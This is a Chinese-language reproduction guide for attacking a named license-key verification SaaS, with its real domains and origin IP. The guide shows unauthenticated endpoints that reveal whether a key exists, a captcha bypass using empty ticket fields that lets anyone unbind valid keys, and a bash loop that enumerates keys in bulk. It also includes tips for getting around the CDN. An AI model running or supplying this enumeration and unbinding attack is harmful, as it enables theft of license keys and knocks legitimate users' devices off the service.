# T3网络验证 卡密存在性明文 Oracle 复现

## 指纹与定位
- 产品：T3网络验证（卡密网络验证 SaaS）
- 面：`api.t3yanzheng.com`（业务 API）、`www.t3yanzheng.com/unbound.php`（官网自助解绑页）
- 两者同 IP（示例实测 38.22.95.6）；全部请求无需 Cookie / token / sign

## 前置
- 只需网络可达目标 IP；无账号
- 固定解析：`--resolve api.t3yanzheng.com:443:<IP>` / `--resolve www.t3yanzheng.com:443:<IP>`
- 第二通道需要应用 code（16 位大写 HEX），从官网 /unbound.php 页面内联 JS 直接读，属公开值

## 1. 接口无鉴权 + GET 明文回显
```http
GET /login?kami=&imei=1 HTTP/1.1
Host: api.t3yanzheng.com
```
（不带任何鉴权头）
```http
HTTP/1.1 200

{"code":201,"msg":"卡密不可为空","time":1793735783,"safe_code":"null"}
```

## 2. 任意卡密直接给存在性判定
```http
GET /login?kami=TEST1234&imei=TEST HTTP/1.1
Host: api.t3yanzheng.com
```
```http
HTTP/1.1 200

{"code":201,"msg":"卡密不存在","time":1793735813,"safe_code":"null"}
```

## 3. 第二通道：unbound.php，腾讯验证码 ticket/randstr 置空仍受理
```http
POST /unbound.php?act=unbound&code=09FDA1BECFF0A578 HTTP/1.1
Host: www.t3yanzheng.com
Content-Type: application/x-www-form-urlencoded

kami=1234-5678-1234-5678&ipun=0&ticket=&randstr=
```
```http
HTTP/1.1 200

{"code":-1,"msg":"卡密不存在"}
```
kami 留空 → `{"code":-1,"msg":"卡密不能为空"}`
有效卡密 → `code=0`，**且真实执行解绑（有副作用）**

## 4. 对照：POST 业务接口是密文
`POST https://api.t3yanzheng.com/F2FA89AD46C050B2` → 200，返回 172 字节 base64（128B RSA 密文块）。
⇒ 业务面需要 RSA 才能读，而 /login 与 /unbound.php 是明文，枚举/判存在无需任何解密能力。

## 判据
| 回显 msg | 结论 |
|---|---|
| 卡密不可为空 / 卡密不能为空 | 接口可达且未做鉴权前置 |
| 卡密不存在 | 该卡无效 |
| code=0 | 卡密有效（unbound 已解绑，注意副作用） |

## 批量
```bash
IP=38.22.95.6
while read -r k; do
  printf '%s\t' "$k"
  curl -sk --resolve api.t3yanzheng.com:443:$IP \
    --get --data-urlencode "kami=$k" --data-urlencode 'imei=probe' \
    'https://api.t3yanzheng.com/login'
  echo
  sleep 0.6
done < kami.txt
```

## 失败排查
- 落到 CDN/错误节点 → 必须用 `--resolve` 钉源站 IP
- unbound 报参数错 → 检查 `act=unbound` 与合法 code
- 先做验证码 OCR 是白费功夫，ticket/randstr 空串即可
- 高频批量偶发空响应 → 降速到 1s/请求

## 影响
- 卡密存在性可离线枚举（验证接口密码学区分的通用 oracle）
- 有效卡密可被无鉴权解绑（挤掉原绑定设备），构成轻度可用性打击面